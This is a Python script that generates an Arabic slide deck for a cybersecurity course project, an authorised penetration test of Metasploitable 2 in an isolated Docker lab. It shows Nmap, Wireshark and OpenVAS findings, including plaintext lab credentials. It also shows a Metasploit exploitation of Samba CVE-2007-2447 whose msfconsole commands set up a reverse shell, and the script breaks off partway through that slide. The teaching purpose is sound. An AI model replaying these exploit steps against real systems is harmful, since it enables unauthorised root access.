#!/usr/bin/env python3
"""Generate the Arabic RTL presentation as HTML slides, then render each to PNG."""
import json, pathlib, html, subprocess, sys, time

ROOT = pathlib.Path(__file__).resolve().parent.parent
OUT = ROOT / "presentation"
PNG = OUT / "png"
OUT.mkdir(exist_ok=True)
PNG.mkdir(exist_ok=True)

DATA = ROOT / "data"
nmap = json.loads((DATA / "nmap.json").read_text())
pcap = json.loads((DATA / "pcap.json").read_text())
ov = {}
if (DATA / "openvas.json").exists():
    ov = json.loads((DATA / "openvas.json").read_text())

TOTAL_SLIDES = 20
esc = lambda s: html.escape(str(s))

# ---------- derive data ----------
ports = [p for p in nmap["ports"] if p["state"] == "open"]
CAT = {
    "web": ("Web", "#22d3ee"), "remote": ("Remote", "#fb7185"),
    "db": ("DB", "#34d399"), "other": ("Other", "#a78bfa"),
}
CAT_OF = {
    21: "remote", 22: "remote", 23: "remote", 25: "other", 80: "web", 111: "other",
    139: "remote", 445: "remote", 512: "remote", 513: "remote", 514: "remote",
    1099: "other", 1524: "remote", 2121: "remote", 3306: "db", 3632: "remote",
    5432: "db", 5900: "remote", 6000: "other", 6667: "remote", 6697: "remote",
    8009: "web", 8180: "web", 8787: "other", 38657: "other",
}
cat_counts = {}
for p in ports:
    c = CAT_OF.get(int(p["port"]), "other")
    cat_counts[c] = cat_counts.get(c, 0) + 1

sev = ov.get("severities", {"critical": 0, "high": 0, "medium": 0, "low": 0, "log": 0})
vulns = ov.get("vulns", [])
critical_total = sum(sev.values()) if sum(sev.values()) else ov.get("total", 0)
cvss_max = ov.get("cvss_max", 10.0)
scan_duration = ov.get("duration", "")

SEV_COLORS = {"critical": "#fb7185", "high": "#fb923c", "medium": "#fbbf24", "low": "#34d399", "log": "#60a5fa"}
SEV_AR = {"critical": "حرجة", "high": "عالية", "medium": "متوسطة", "low": "منخفضة", "log": "معلوماتية"}


def svg_donut(segments, center, sub, size=300, thick=34):
    total = sum(v for _, v, _ in segments) or 1
    r = (size - thick) / 2 - 4
    cx = cy = size / 2
    circ = 2 * 3.14159265 * r
    off = 0.0
    arcs = []
    for _, val, color in segments:
        if not val:
            continue
        dash = val / total * circ
        arcs.append(
            f'<circle cx="{cx}" cy="{cy}" r="{r:.1f}" fill="none" stroke="{color}" stroke-width="{thick}" '
            f'stroke-dasharray="{dash:.2f} {circ - dash:.2f}" stroke-dashoffset="{-off:.2f}" '
            f'transform="rotate(-90 {cx} {cy})"/>'
        )
        off += dash
    return f'''<svg viewBox="0 0 {size} {size}" width="{size}" height="{size}">
      <circle cx="{cx}" cy="{cy}" r="{r:.1f}" fill="none" stroke="#16213a" stroke-width="{thick}"/>
      {''.join(arcs)}
      <text x="{cx}" y="{cy - 2}" text-anchor="middle" fill="#e8eefc" font-family="Tajawal" font-size="{int(size * .21)}" font-weight="900">{esc(center)}</text>
      <text x="{cx}" y="{cy + 34}" text-anchor="middle" fill="#94a3b8" font-family="Tajawal" font-size="{int(size * .062)}">{esc(sub)}</text>
    </svg>'''


def hbar(label, val, maxv, color, note=""):
    pct = max(2, min(100, val / maxv * 100)) if maxv else 2
    return f'''<div class="hbar"><div class="hbar-top"><b>{esc(label)}</b><span>{esc(note)}</span></div>
      <div class="track"><div class="fill" style="width:{pct:.1f}%;background:{color}"></div></div></div>'''


def card(icon, title, text, accent="#22d3ee", cls=""):
    return f'''<div class="card {cls}"><div class="card-ic" style="--ac:{accent}">{icon}</div>
      <div><h4>{title}</h4><p>{text}</p></div></div>'''


def head(phase, title, sub="", num=0):
    return f'''<header class="s-head">
      <div class="s-brand"><span class="brand-mark">◈</span><span>CyberLab</span></div>
      <div class="s-phase">{phase}</div>
      <div class="s-num">{num:02d} <span>/ {TOTAL_SLIDES:02d}</span></div>
    </header>
    <div class="s-title-wrap"><h2>{title}</h2>{f'<p>{sub}</p>' if sub else ''}</div>'''


def foot(dark=True):
    return '''<footer class="s-foot"><span>مقرر أساسيات الأمن السيبراني — المشروع العملي</span>
      <span class="foot-line"></span><span>Nmap · Wireshark · OpenVAS · Metasploit</span></footer>'''


def slide(num, inner, cls=""):
    return f'<section class="slide {cls}" data-num="{num}">{inner}</section>'


S = []

# ================= 1. COVER =================
S.append(slide(1, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div><div class="orb orb-b"></div><div class="orb orb-c"></div>
  <div class="cover">
    <div class="cover-copy">
      <div class="cover-kicker"><span class="live-dot"></span> مشروع عملي · مقرر أساسيات الأمن السيبراني</div>
      <div class="cover-case">Case 1 — Legacy File Server · FTP · SMB/Samba · Telnet</div>
      <h1>التقييم الأمني<br><span class="grad">للشبكات واكتشاف الثغرات</span></h1>
      <p class="cover-sub">من اكتشاف الخدمات إلى جلسة <b>root</b> — تقييم كامل موثّق بالأدلة<br>داخل شبكة افتراضية معزولة ومصرّح بها</p>
      <div class="cover-tools">
        <span>Kali Linux</span><span>Nmap</span><span>Wireshark</span><span>OpenVAS</span><span>Metasploit</span>
      </div>
      <div class="cover-stats">
        <div><b>25</b><span>منفذًا مفتوحًا</span></div>
        <div><b>299</b><span>حزمة محللة</span></div>
        <div><b>95,109</b><span>فحص NVT</span></div>
        <div><b>root</b><span>وصول مؤكد</span></div>
      </div>
    </div>
    <div class="cover-visual">
      <div class="radar"><div class="ring r1"></div><div class="ring r2"></div><div class="ring r3"></div>
        <div class="cross"></div><div class="sweep"></div><div class="core"></div>
        <span class="blip" style="top:26%;left:62%"></span><span class="blip red" style="top:44%;left:32%"></span>
        <span class="blip" style="top:67%;left:57%"></span><span class="blip red" style="top:33%;left:41%"></span>
        <span class="lbl" style="top:22%;left:64%">21 · FTP</span><span class="lbl" style="top:42%;left:12%">445 · SMB</span>
        <span class="lbl" style="top:70%;left:58%">1524 · SHELL</span>
      </div>
      <div class="fcard f1"><span class="fc-ic red">▲</span><div><small>أعلى خطورة</small><b>CVSS 10.0</b></div></div>
      <div class="fcard f2"><span class="fc-ic green">✓</span><div><small>الوصول النهائي</small><b>uid=0(root)</b></div></div>
      <div class="fcard f3"><span class="fc-ic cyan">◆</span><div><small>الهدف</small><b>172.28.0.10</b></div></div>
    </div>
  </div>
  <footer class="cover-foot"><span>13 ديسمبر 2026</span><span class="foot-line"></span><span>بيئة Docker معزولة · labnet 172.28.0.0/24</span></footer>
''', "cover-slide"))

# ================= 2. WORKFLOW =================
phases = [
    ("01", "الاستطلاع", "Nmap", "25 منفذًا · إصدارات الخدمات", "#22d3ee"),
    ("02", "تحليل الحركة", "Wireshark", "299 حزمة · بروتوكولات مكشوفة", "#34d399"),
    ("03", "تقييم الثغرات", "OpenVAS", "95,109 فحصًا · تصنيف CVSS", "#a78bfa"),
    ("04", "اختبار الاستغلال", "Metasploit", "جلسة root موثّقة", "#fb7185"),
    ("05", "التقرير والتوصيات", "Report", "مخاطر · معالجة · تحقق", "#fbbf24"),
]
phase_html = ""
for i, (n, t, tool, out, c) in enumerate(phases):
    phase_html += f'''<div class="phase" style="--ac:{c}">
      <div class="phase-num">{n}</div><div class="phase-ic">{['◉','◈','⬡','⚡','▤'][i]}</div>
      <h3>{t}</h3><div class="phase-tool">{tool}</div><p>{out}</p>
    </div>'''
    if i < 4:
        phase_html += '<div class="phase-arrow">←</div>'

S.append(slide(2, f'''
  <div class="bg-grid"></div><div class="orb orb-b"></div>
  {head("منهجية العمل", "من الاستطلاع إلى الدليل", "سلسلة مترابطة — مخرجات كل مرحلة هي مدخلات المرحلة التالية", 2)}
  <div class="phase-row">{phase_html}</div>
  <div class="three-col">
    {card("◎", "نطاق محدد", "شبكة Docker معزولة بالكامل: لا اتصال خارجي ولا أهداف خارج 172.28.0.0/24.", "#22d3ee")}
    {card("◈", "أدلة حقيقية", "كل رقم في هذا العرض مأخوذ من مخرجات أدوات فعلية: XML وPCAP وسجلات جلسات.", "#34d399")}
    {card("▣", "قابلية التكرار", "أوامر واضحة وخطوات موثقة تسمح لأي عضو في الفريق بإعادة التنفيذ والشرح.", "#a78bfa")}
  </div>
  <div class="callout wide"><b>القاعدة الذهبية:</b> لا ننتقل إلى مرحلة قبل توثيق مخرجات المرحلة الحالية — كل نتيجة قابلة للتتبع إلى دليلها الخام.</div>
  {foot()}
'''))

# ================= 3. LAB =================
S.append(slide(3, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div>
  {head("بيئة المعمل", "شبكة معزولة… بتصريح كامل", "Docker bridge مخصصة للاختبار، لا تلامس أي شبكة إنتاج", 3)}
  <div class="lab-wrap">
    <div class="shot big"><img src="file://{ROOT}/report/assets/topology.png" alt="topology"></div>
    <div class="lab-side">
      <div class="mini"><span class="mini-k">الشبكة</span><b class="mono">labnet</b><span class="mini-v">172.28.0.0/24</span></div>
      <div class="mini"><span class="mini-k">المهاجم</span><b class="mono">172.28.0.1</b><span class="mini-v">Kali Linux</span></div>
      <div class="mini"><span class="mini-k">الهدف</span><b class="mono">172.28.0.10</b><span class="mini-v">Metasploitable 2</span></div>
      <div class="mini"><span class="mini-k">العزل</span><b>Docker bridge</b><span class="mini-v">لا اتصال خارجي</span></div>
    </div>
  </div>
  <div class="three-col tight">
    {card("◍", "لماذا Docker؟", "عزل شبكي فوري، إعادة بناء سريعة، ولقطة حالة نظيفة لكل تجربة.", "#22d3ee")}
    {card("⚑", "حدود التصريح", "جميع الاختبارات داخل /24 فقط؛ لا مسح أو استغلال لأي جهاز خارج المعمل.", "#fb7185")}
    {card("▤", "قابلية الإعادة", "ملف شبكة وأوامر موثقة تسمح بإعادة بناء المعمل من الصفر.", "#34d399")}
  </div>
  {foot()}
'''))

# ================= 4. TOOLS =================
tools = [
    ("Kali Linux", "6.19.14", "منصة التنفيذ", "#22d3ee"),
    ("Nmap", "7.99", "الاستطلاع", "#34d399"),
    ("Wireshark / tshark", "4.6.6", "تحليل الحزم", "#a78bfa"),
    ("OpenVAS / GVM", "26.41", "فحص الثغرات", "#fbbf24"),
    ("GSA", "28.3", "واجهة التقارير", "#fb923c"),
    ("Metasploit", "6.4.135", "اختبار الاستغلال", "#fb7185"),
    ("Docker Engine", "28.x", "شبكة المعمل", "#60a5fa"),
    ("Python + Selenium", "3.13 / 4.31", "الأتمتة والأدلة", "#c4b5fd"),
]
tools_html = "".join(f'''<div class="tool" style="--ac:{c}">
  <div class="tool-head"><span class="tool-dot"></span><b>{esc(n)}</b></div>
  <div class="tool-ver mono">{esc(v)}</div><div class="tool-role">{esc(r)}</div>
  <div class="tool-ok">✓ تم التحقق</div></div>''' for n, v, r, c in tools)
S.append(slide(4, f'''
  <div class="bg-grid"></div><div class="orb orb-c"></div>
  {head("جاهزية الأدوات", "كل أداة… جُرّبت قبل أن تُذكر", "تحقق عملي من الإصدار والتشغيل في 13 ديسمبر 2026 — وليس مجرد قائمة في تقرير", 4)}
  <div class="tools-grid">{tools_html}</div>
  <div class="tool-strip">
    <div><span>فحص الإصدارات</span><b>—version</b></div><div class="vline"></div>
    <div><span>اختبار التشغيل</span><b>أوامر فعلية</b></div><div class="vline"></div>
    <div><span>التحقق من الخدمات</span><b>systemctl · ss</b></div><div class="vline"></div>
    <div><span>النتيجة</span><b class="green">8 / 8 تعمل</b></div>
  </div>
  {foot()}
'''))

# ================= 5. NMAP APPROACH =================
S.append(slide(5, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div>
  {head("المرحلة 01 · الاستطلاع", "أول خطوة: رسم سطح الهجوم", "مسح شامل لكل المنافذ مع كشف الإصدارات والسكربتات الافتراضية", 5)}
  <div class="cmd-block">
    <div class="cmd-bar"><span class="dots"><i></i><i></i><i></i></span><span>kali@kali: ~/cyberlab</span><span class="cmd-badge">NMAP 7.99</span></div>
    <div class="cmd-line" dir="ltr"><span class="prompt">$</span> sudo nmap -sS -sV -sC -O -p- -T4 172.28.0.10</div>
    <div class="cmd-out" dir="ltr"><span class="cyan">Nmap scan report for 172.28.0.10</span> · Host is up (0.0000060s latency)<br>
      Not shown: <span class="white">65,510 closed tcp ports</span> (reset) · <span class="green">25 open ports</span></div>
  </div>
  <div class="stat-row">
    <div class="stat"><span>إجمالي المنافذ المفحوصة</span><b>65,535</b><small>TCP · SYN scan</small></div>
    <div class="stat hot"><span>منافذ مفتوحة</span><b>25</b><small>0.04% من السطح</small></div>
    <div class="stat"><span>زمن المسح</span><b>96.41<em>ث</em></b><small>-T4 · سريع</small></div>
    <div class="stat"><span>أجهزة نشطة</span><b>2</b><small>ARP response</small></div>
  </div>
  <div class="three-col">
    {card("◉", "اكتشاف الأجهزة", "استجابة ARP مباشرة من 172.28.0.10 — الجهاز نشط ومتاح على الجسر.", "#22d3ee")}
    {card("▤", "نظام التشغيل", "بصمة Linux 4.15 – 5.19 مع تطابق Samba 3.0.20-Debian.", "#a78bfa")}
    {card("⚑", "قيمة المرحلة", "25 منفذًا وإصدارات دقيقة تحدد بالضبط ما سيفحصه OpenVAS لاحقًا.", "#34d399")}
  </div>
  {foot()}
'''))

# ================= 6. NMAP RESULTS =================
cat_items = "".join(f'''<div class="cat"><span class="cat-sw" style="background:{CAT[c][1]}"></span><b>{CAT[c][0]}</b><span>{cat_counts.get(c,0)}</span></div>'''
                   for c in ["remote", "web", "db", "other"])
S.append(slide(6, f'''
  <div class="bg-grid"></div><div class="orb orb-b"></div>
  {head("المرحلة 01 · النتائج", "25 خدمة مفتوحة… بعضها كارثي", "مخرجات Nmap الفعلية: منافذ، خدمات، إصدارات، وسكربتات تحقق", 6)}
  <div class="nmap-wrap">
    <div class="shot nmap-shot"><img src="file://{ROOT}/evidence/nmap_terminal.png" alt="nmap output"></div>
    <div class="nmap-side">
      <div class="cats">{cat_items}</div>
      <div class="mini-list">
        <div class="mini-row"><span class="badge crit">حرج</span><b class="mono">445/tcp</b><span>Samba 3.0.20 — RCE</span></div>
        <div class="mini-row"><span class="badge crit">حرج</span><b class="mono">1524/tcp</b><span>bindshell — root مباشرة</span></div>
        <div class="mini-row"><span class="badge crit">حرج</span><b class="mono">21/tcp</b><span>vsftpd 2.3.4 — باب خلفي</span></div>
        <div class="mini-row"><span class="badge crit">حرج</span><b class="mono">3632/tcp</b><span>distccd — RCE</span></div>
        <div class="mini-row"><span class="badge high">مرتفع</span><b class="mono">23/tcp</b><span>Telnet — نص صريح</span></div>
      </div>
      <div class="note-box">التفاصيل الكاملة للمنافذ الـ25 متاحة في تقرير Nmap المرفق (XML / Nmap / GNMAP).</div>
    </div>
  </div>
  {foot()}
'''))

# ================= 7. DANGEROUS SERVICES =================
danger = [
    ("21", "vsftpd 2.3.4", "CVE-2011-2523", "باب خلفي يفتح 6200 بصلاحيات root — تم التحقق بـ NSE.", "critical"),
    ("445", "Samba 3.0.20", "CVE-2007-2447", "تنفيذ أوامر عن بُعد بدون مصادقة — مسار الاستغلال المعتمد.", "critical"),
    ("1524", "bindshell", "—", "جذر مفتوح مباشرة: أي اتصال يحصل على shell فورًا.", "critical"),
    ("3632", "distccd", "CVE-2004-2687", "تنفيذ أوامر عبر مترجم موزّع مكشوف.", "critical"),
    ("6667", "UnrealIRCd", "CVE-2010-2075", "باب خلفي في الإصدارات المصابة.", "critical"),
    ("23", "Telnet", "—", "بيانات الدخول والأوامر كنص واضح على الشبكة.", "high"),
]
danger_html = "".join(f'''<div class="dang {s}"><div class="dang-top"><b class="mono">{p}/tcp</b>
  <span class="badge { 'crit' if s=='critical' else 'high' }">{'حرج' if s=='critical' else 'مرتفع'}</span></div>
  <h4>{esc(n)}</h4><div class="dang-cve mono">{esc(cve)}</div><p>{esc(d)}</p></div>''' for p, n, cve, d, s in danger)
S.append(slide(7, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div>
  {head("المرحلة 01 · التحليل", "ليست مجرد منافذ… بل أبواب مفتوحة", "كل خدمة قديمة مكشوفة تزيد احتمال وجود مسار جاهز للاستغلال", 7)}
  <div class="dang-grid">{danger_html}</div>
  <div class="callout wide danger"><b>ملاحظة مهمة:</b> خمس من هذه الخدمات لها ثغرات RCE معروفة أو أبواب خلفية — لا حاجة لثغرة يوم-صفر لاختراق هذا الهدف.</div>
  {foot()}
'''))

# ================= 8. WIRESHARK STATS =================
raw = {k: v for k, v in pcap["protocols"].items()}
tcp_total = raw.get("TCP", {}).get("frames", 0)
http_n = raw.get("HTTP", {}).get("frames", 0)
ftp_n = raw.get("FTP", {}).get("frames", 0)
ftpdata_n = raw.get("FTP-DATA", {}).get("frames", 0)
telnet_n = raw.get("TELNET", {}).get("frames", 0)
arp_n = raw.get("ARP", {}).get("frames", 0)
tcp_other = max(tcp_total - http_n - ftp_n - ftpdata_n - telnet_n, 0)
proto_segments = [("TCP", tcp_other, "#22d3ee"), ("HTTP", http_n, "#a78bfa"), ("FTP", ftp_n, "#34d399"),
                  ("FTP-DATA", ftpdata_n, "#fbbf24"), ("Telnet", telnet_n, "#fb7185"), ("ARP", arp_n, "#f472b6")]
proto_legend = "".join(f'''<div class="leg"><span style="background:{c}"></span><b>{n}</b><em>{v}</em></div>''' for n, v, c in proto_segments if v)
S.append(slide(8, f'''
  <div class="bg-grid"></div><div class="orb orb-c"></div>
  {head("المرحلة 02 · تحليل الحركة", "ماذا تخبرنا 299 حزمة؟", "التقاط فعلي على جسر labnet أثناء الاستطلاع وتسجيلات الدخول", 8)}
  <div class="pcap-wrap">
    <div class="pcap-chart">
      {svg_donut([(n, v, c) for n, v, c in proto_segments], str(pcap["packets"]), "حزمة ملتقطة", 330, 38)}
      <div class="legs">{proto_legend}</div>
    </div>
    <div class="pcap-side">
      <div class="stat-grid">
        <div class="stat"><span>الحزم</span><b>299</b><small>10.8 ثانية</small></div>
        <div class="stat"><span>الحجم</span><b>54<em>KB</em></b><small>lab_traffic.pcap</small></div>
        <div class="stat"><span>جلسات FTP</span><b>1</b><small>USER + PASS</small></div>
        <div class="stat"><span>جلسات Telnet</span><b>1</b><small>بيانات أوامر</small></div>
      </div>
      <div class="callout wide"><b>الالتقاط:</b> <span class="mono" dir="ltr">tshark -i br-b3c3474a455c -w lab_traffic.pcap</span><br>ثم تحليل الحزم في Wireshark مع فلاتر FTP / Telnet / HTTP.</div>
    </div>
  </div>
  <div class="three-col tight">
    {card("◈", "بروتوكولات قديمة", "FTP وTelnet يحملان البيانات والأوامر دون أي تشفير.", "#fb7185")}
    {card("◉", "اتصالات مباشرة", "كل الحركة بين 172.28.0.1 و172.28.0.10 — لا وسطاء ولا تشفير.", "#22d3ee")}
    {card("▤", "قيمة المرحلة", "حددنا بالضبط أي جلسات تستحق تحليلًا معمقًا: FTP ثم Telnet ثم HTTP.", "#34d399")}
  </div>
  {foot()}
'''))

# ================= 9. WIRESHARK EVIDENCE =================
S.append(slide(9, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div>
  {head("المرحلة 02 · الدليل", "كلمة المرور… ظهرت أمام الجميع", "لقطة حقيقية من Wireshark لجلسة FTP: اسم المستخدم وكلمة المرور في نص صريح", 9)}
  <div class="ev-wrap">
    <div class="shot ev-shot"><img src="file://{ROOT}/evidence/wireshark_main.png" alt="wireshark ftp">
      <div class="shot-tag">Wireshark · filter: ftp</div></div>
    <div class="ev-side">
      <div class="cred"><div class="cred-head"><span>FTP</span><span class="badge crit">نص صريح</span></div>
        <div class="cred-line" dir="ltr"><b>USER</b> msfadmin</div><div class="cred-line" dir="ltr"><b>PASS</b> msfadmin</div>
        <div class="cred-note">الحزمتان 260 و263</div></div>
      <div class="cred telnet"><div class="cred-head"><span>Telnet</span><span class="badge high">جلسة أوامر</span></div>
        <div class="cred-line" dir="ltr"><b>login:</b> msfadmin</div><div class="cred-line" dir="ltr"><b>cmd:</b> id; uname -a</div>
        <div class="cred-note">الحزم 291 – 295</div></div>
      <div class="callout wide danger"><b>الأثر:</b> أي شخص على الشبكة يلتقط هذه الجلسة يحصل على بيانات دخول صالحة — وإعادة استخدامها في SSH تضاعف الاختراق.</div>
    </div>
  </div>
  <div class="shot-strip"><div class="shot small"><img src="file://{ROOT}/evidence/wireshark_follow.png" alt="follow stream"></div>
    <div class="strip-text"><b>Follow TCP Stream</b><p>إعادة بناء جلسة FTP كاملة: تسلسل الأوامر والردود، بما فيها LIST ثم QUIT — دليل قاطع على نقل غير مشفر.</p></div></div>
  {foot()}
'''))

# ================= 10. OPENVAS PIPELINE =================
S.append(slide(10, f'''
  <div class="bg-grid"></div><div class="orb orb-b"></div>
  {head("المرحلة 03 · فحص الثغرات", "من عنوان IP… إلى تقرير CVSS", "استخدمنا نفس الهدف المكتشف في Nmap لتشغيل فحص Full and fast", 10)}
  <div class="ov-wrap">
    <div class="shot ov-shot"><img src="file://{ROOT}/evidence/gsa_tasks.png" alt="GSA tasks">
      <div class="shot-tag">Greenbone Security Assistant · Tasks</div></div>
    <div class="ov-side">
      <div class="pipe">
        <div class="pipe-step"><span>1</span><div><b>الهدف من Nmap</b><small class="mono">172.28.0.10</small></div></div>
        <div class="pipe-step"><span>2</span><div><b>Full and fast</b><small>14 Scan Config · QoD 70%</small></div></div>
        <div class="pipe-step"><span>3</span><div><b>OpenVAS Default</b><small>95,109 فحص NVT</small></div></div>
        <div class="pipe-step last"><span>4</span><div><b>نتائج قابلة للتصدير</b><small>XML · PDF · CVSS</small></div></div>
      </div>
      <div class="mini-grid">
        <div class="mini"><span class="mini-k">المكوّن</span><b>GVM 26.41</b><span class="mini-v">GSA 28.3.0</span></div>
        <div class="mini"><span class="mini-k">Task</span><b>CyberLab — Full and Fast</b><span class="mini-v">Running → Done</span></div>
        <div class="mini"><span class="mini-k">Target</span><b class="mono">172.28.0.10</b><span class="mini-v">Metasploitable 2</span></div>
        <div class="mini"><span class="mini-k">Report ID</span><b class="mono" style="font-size:12px">{esc((ov.get('report_id') or '—')[:18])}…</b><span class="mini-v">قابل للتصدير</span></div>
      </div>
    </div>
  </div>
  <div class="callout wide"><b>لماذا OpenVAS؟</b> يربط كل نتيجة بمعرّف CVE ودرجة CVSS وحل مقترح — وهذا ما يحوّل «منفذًا مفتوحًا» إلى «خطر قابل للقياس».</div>
  {foot()}
'''))

# ================= 11. OPENVAS SEVERITY =================
segs = [(SEV_AR[k], sev.get(k, 0), SEV_COLORS[k]) for k in ["critical", "high", "medium", "low", "log"] if sev.get(k, 0) > 0]
legend = "".join(f'''<div class="leg"><span style="background:{SEV_COLORS[k]}"></span><b>{SEV_AR[k]}</b><em>{sev.get(k,0)}</em></div>''' for k in ["critical", "high", "medium", "low", "log"])
top_cvss = sorted([v for v in vulns if v.get("cvss")], key=lambda x: -x["cvss"])[:7]
bars = "".join(hbar(v["name"][:52], v["cvss"], 10, SEV_COLORS.get(v["severity"], "#fbbf24"), f'{v["cvss"]:.1f}') for v in top_cvss) or '<div class="note-box">في انتظار اكتمال الفحص…</div>'
S.append(slide(11, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div>
  {head("المرحلة 03 · النتائج", "خريطة المخاطر: ماذا وجد OpenVAS؟", "تصنيف النتائج وفق CVSS v3 — كل ثغرة مرتبطة بمنفذ وCVE وحل", 11)}
  <div class="sev-wrap">
    <div class="sev-chart">{svg_donut(segs, str(critical_total), "ثغرة مكتشفة", 310, 38)}
      <div class="legs">{legend}</div></div>
    <div class="sev-cards">
      <div class="sev-card crit"><span>حرجة</span><b>{sev.get('critical',0)}</b><small>CVSS 9.0 – 10.0 · {round(sev.get('critical',0)/max(critical_total,1)*100)}%</small></div>
      <div class="sev-card high"><span>عالية</span><b>{sev.get('high',0)}</b><small>CVSS 7.0 – 8.9 · {round(sev.get('high',0)/max(critical_total,1)*100)}%</small></div>
      <div class="sev-card med"><span>متوسطة</span><b>{sev.get('medium',0)}</b><small>CVSS 4.0 – 6.9 · {round(sev.get('medium',0)/max(critical_total,1)*100)}%</small></div>
      <div class="sev-card low"><span>منخفضة</span><b>{sev.get('low',0)}</b><small>CVSS 0.1 – 3.9 · {round(sev.get('low',0)/max(critical_total,1)*100)}%</small></div>
    </div>
  </div>
  <div class="sev-bars"><h3>أعلى الثغرات حسب CVSS</h3>{bars}</div>
  <div class="callout wide"><b>الخلاصة:</b> وجود {sev.get('critical',0)} ثغرة حرجة يكفي لتصنيف الهدف بالكامل «حرجًا» — لا نحتاج إلى تجميع عدة ثغرات لبناء مسار هجوم.</div>
  {foot()}
'''))

# ================= 12. TOP VULNS =================
rows = ""
for v in sorted(vulns, key=lambda x: -x.get("cvss", 0))[:9]:
    c = SEV_COLORS.get(v["severity"], "#fbbf24")
    rows += f'''<tr><td><span class="score" style="color:{c}">{v['cvss']:.1f}</span></td>
      <td class="vname">{esc(v['name'][:64])}</td><td class="mono">{esc(v.get('cve') or '—')}</td>
      <td class="mono">{esc(v.get('port') or '—')}</td>
      <td><span class="badge {'crit' if v['severity']=='critical' else ('high' if v['severity']=='high' else ('med' if v['severity']=='medium' else 'low'))}">{SEV_AR.get(v['severity'], v['severity'])}</span></td></tr>'''
if not rows:
    rows = '<tr><td colspan="5" class="muted" style="text-align:center;padding:30px">سيتم ملء الجدول من تقرير OpenVAS بعد اكتمال الفحص.</td></tr>'
S.append(slide(12, f'''
  <div class="bg-grid"></div><div class="orb orb-c"></div>
  {head("المرحلة 03 · التفاصيل", "أبرز الثغرات القابلة للاستغلال", "مرتبة حسب الخطورة — الاسم وCVE والمنفذ ودرجة CVSS", 12)}
  <div class="table-card">
    <table class="vtable"><thead><tr><th>CVSS</th><th>الثغرة</th><th>CVE</th><th>المنفذ</th><th>التصنيف</th></tr></thead>
    <tbody>{rows}</tbody></table>
  </div>
  <div class="three-col tight">
    {card("⚑", "اختيار واعٍ", "الثغرة المختارة للاختبار يجب أن تكون قابلة للاستغلال عن بُعد وبوحدة Metasploit مستقرة.", "#fb7185")}
    {card("◈", "ربط المراحل", "كل ثغرة في الجدول مرتبطة بمنفذ اكتشفه Nmap — لا نتائج عشوائية.", "#22d3ee")}
    {card("▤", "قابلية المعالجة", "لكل ثغرة حل مقترح وإجراء تحقق — وليس مجرد وصف للخطر.", "#34d399")}
  </div>
  {foot()}
'''))

# ================= 13. CHOSEN VULN =================
S.append(slide(13, f'''
  <div class="bg-grid"></div><div class="orb orb-a"></div>
  <div class="vuln-hero">
    <div class="vuln-hero-copy">
      <div class="mono cvss-id">CVE-2007-2447 · Samba 3.0.20</div>
      <h2>تنفيذ أوامر عن بُعد<br><span class="grad">بدون مصادقة… وبصلاحيات root</span></h2>
      <p>خطأ في معالجة <span class="mono">username map script</span>: يُمرَر اسم المستخدم إلى shell دون تعقيم، ما يسمح بحقن أوامر عبر جلسة SMB عادية.</p>
    </div>
    <div class="vuln-badge">CVSS <b>10.0</b><span>NVD · CRITICAL</span></div>
  </div>
  <div class="vuln-facts">
    <div class="fact"><span>المنافذ</span><b class="mono">139 / 445</b></div>
    <div class="fact"><span>المتطلبات</span><b>بدون بيانات دخول</b></div>
    <div class="fact"><span>التأثير</span><b class="red">RCE كامل</b></div>
    <div class="fact"><span>وحدة MSF</span><b class="mono" style="font-size:13px">usermap_script</b></div>
    <div class="fact"><span>ترتيب MSF</span><b>Excellent</b></div>
    <div class="fact"><span>OpenVAS NVT</span><b>6.0 · متوسط</b></div>
  </div>
  <div class="two-col">
    <div class="panel"><h3>لماذا هذه الثغرة تحديدًا؟</h3>
      <ul class="ticks">
        <li>عن بُعد بالكامل — لا حاجة لجهاز داخل الشبكة.</li>
        <li>بدون مصادقة — لا كلمات مرور ولا حسابات.</li>
        <li>تؤدي مباشرة إلى <b>root</b> وليس مستخدمًا محدودًا.</li>
        <li>وحدة Metasploit مستقرة ومرتبة Excellent.</li>
        <li>الإصدار مؤكد من Nmap: Samba 3.0.20-Debian.</li>
      </ul></div>
    <div class="panel"><h3>سلسلة التحقق</h3>
      <div class="verify-chain">
        <div><span>01</span>Nmap يؤكد الإصدار</div>
        <div><span>02</span>OpenVAS يصنّف CVE</div>
        <div><span>03</span>Metasploit يطابق الوحدة</div>
        <div><span>04</span>جلسة root موثّقة</div>
      </div>
      <div class="note-box">النتيجة: الثغرة ليست نظرية — تم اختبارها فعليًا داخل المعمل.</div>
    </div>
  </div>
  {foot()}
'''))

# ================= 14. METASPLOIT MODULE =================
S.append(slide(14, f'''
  <div class="bg-grid"></div><div class="orb orb-b"></div>
  {head("المرحلة 04 · اختبار الاستغلال", "من ثغرة… إلى وحدة جاهزة", "التحقق من توافق الوحدة مع الإصدار قبل أي تنفيذ", 14)}
  <div class="msf-wrap">
    <div class="msf-table">
      <div class="row"><span>Module</span><b class="mono">exploit/multi/samba/usermap_script</b></div>
      <div class="row"><span>CVE</span><b class="mono">CVE-2007-2447</b></div>
      <div class="row"><span>Rank</span><b class="green">Excellent</b></div>
      <div class="row"><span>Payload</span><b class="mono">cmd/unix/reverse</b></div>
      <div class="row"><span>RHOSTS</span><b class="mono">172.28.0.10</b></div>
      <div class="row"><span>LHOST : LPORT</span><b class="mono">172.28.0.1 : 4445</b></div>
      <div class="row"><span>Privileged</span><b class="red">Yes · root</b></div>
    </div>
    <div class="msf-code">
      <div class="cmd-bar"><span class="dots"><i></i><i></i><i></i></span><span>msfconsole 6.4.135</span></div>
      <pre dir="ltr"><span class="red">msf6</span> &gt; use exploit/multi/samba/usermap_script
<span class="red">msf6</span> exploit &gt; set RHOSTS 172.28.0.10
<span class="red">msf6</span> exploit &gt; set LHOST 172.28.0.1
<span class="red">msf6</span> exploit &gt; set LPORT 4445
<span class="red">msf6</span> exploit &gt; set PAYLOAD cmd/unix/reverse
<span class="red">msf6</span> exploit &gt; <span class="white b">run</span>

<span class="blue">[*]</span> Started reverse TCP double handler…
<span class="blue">[*]</span> Command injection using: <span class="yellow">nohup</span>
<span class="green b">[+] Command shell session 1 opened</span></pre>
    </div>
  </div>
  <div class="three-col tight">
    {card("✓", "توافق الإصدار", "Nmap أكد Samba 3.0.20-Debian — الإصدار المصاب بالضبط.", "#34d399")}
